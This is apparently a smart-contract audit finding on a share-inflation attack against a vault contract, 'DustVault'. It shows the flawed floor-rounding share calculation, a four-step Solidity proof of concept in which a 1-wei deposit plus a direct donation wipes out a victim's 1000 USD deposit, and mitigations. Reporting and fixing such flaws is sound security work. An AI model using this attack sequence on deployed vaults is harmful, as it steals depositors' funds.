# Finding: share inflation drains the first real depositor

**Severity:** Critical (loss of user funds)
**Affected:** `DustVault.sol` — `deposit()` / `previewDeposit()`
**Status:** reproduced in `test/DustVault.t.sol::testShareInflationStealsFirstDeposit`

## Summary

`DustVault` mints shares with floor rounding and keeps no virtual assets, no dead shares
and no minimum-liquidity lock. The first depositor controls the share supply, so they can
inflate the price of a share and make the next deposit round down to **zero shares**.

## Root cause

```solidity
// DustVault.sol
function previewDeposit(uint256 assets) public view returns (uint256) {
    uint256 ts = totalShares;
    uint256 ta = totalAssets();          // asset.balanceOf(address(this))
    if (ts == 0 || ta == 0) return assets;
    return (assets * ts) / ta;           // floor rounding, no virtual shares
}
```

`totalAssets()` is the token balance of the vault, which anyone can raise with a plain
`transfer()`. A donation therefore sets the share price without minting any share.

## Proof of concept

```solidity
// 1. attacker becomes the only holder with 1 wei of assets
vault.deposit(1);                        // totalShares = 1

// 2. attacker inflates the price: 1000 USD donated straight to the vault
usd.transfer(address(vault), 1_000e6);   // totalAssets = 1_000e6 + 1

// 3. victim deposits 1000 USD
uint256 shares = vault.deposit(1_000e6);  // (1_000e6 * 1) / (1_000e6 + 1) = 0

// 4. attacker redeems their single share
vault.withdraw(1);                        // ~2_000e6 + 1, victim holds nothing
```

`forge test --match-test testShareInflationStealsFirstDeposit` asserts that the victim
ends with `0` shares and loses the full 1000 USD deposit, while the attacker is up by
exactly that amount.

## Impact

The first depositor of a freshly deployed vault loses their whole deposit. Any vault that
is re-deployed, or whose supply drops to zero, becomes exploitable again.

## Recommendation

1. Use OpenZeppelin's `ERC4626` with **virtual shares and virtual assets** (or seed the vault
   with dead shares at deployment).
2. Round shares **down** on deposit and **up** on withdraw — never the other way.
3. Enforce a minimum first deposit and lock a small amount of shares at deploy time.
4. Consider a "slippage" parameter on deposit (`minSharesOut`) so the caller can refuse a
   bad fill.
